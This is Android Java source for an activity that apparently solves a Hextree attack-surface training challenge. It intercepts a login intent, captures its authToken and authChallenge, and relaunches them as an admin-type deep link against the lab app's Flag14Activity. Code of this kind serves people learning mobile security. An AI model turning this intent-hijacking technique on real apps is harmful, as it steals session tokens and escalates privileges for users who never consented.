package com.example.flagquest;

import android.content.ComponentName;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.TextView;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.graphics.Insets;
import androidx.core.view.ViewCompat;
import androidx.core.view.WindowCompat;
import androidx.core.view.WindowInsetsCompat;

public class LogInHijack extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_log_in_hijack);

        TextView text = findViewById(R.id.txtLogIn);

        Intent intent = getIntent();
        if (intent != null){
            String dump = Utils.dumpIntent(this, intent);
            text.setText(dump);
            Log.i("LogInHijack", dump);

            Uri data = intent.getData();
            if (data == null) return;

            String authToken = data.getQueryParameter("authToken");
            String authChallenge = data.getQueryParameter("authChallenge");
            if (authChallenge == null || authToken == null) return;

            Uri newLink = new Uri.Builder().scheme("hex").authority("token")
                    .appendQueryParameter("type", "admin")
                    .appendQueryParameter("authToken", authToken)
                    .appendQueryParameter("authChallenge", authChallenge).build();

            Log.i("LogInHijack", "Link gerado: " + newLink.toString());

            Intent atackIntent = new Intent();
            atackIntent.setComponent(new ComponentName(
                    "io.hextree.attacksurface",
                    "io.hextree.attacksurface.activities.Flag14Activity"));
            atackIntent.setData(newLink);
            atackIntent.setAction(Intent.ACTION_VIEW);
            atackIntent.addCategory(Intent.CATEGORY_BROWSABLE);
            startActivity(atackIntent);
        }
    }
}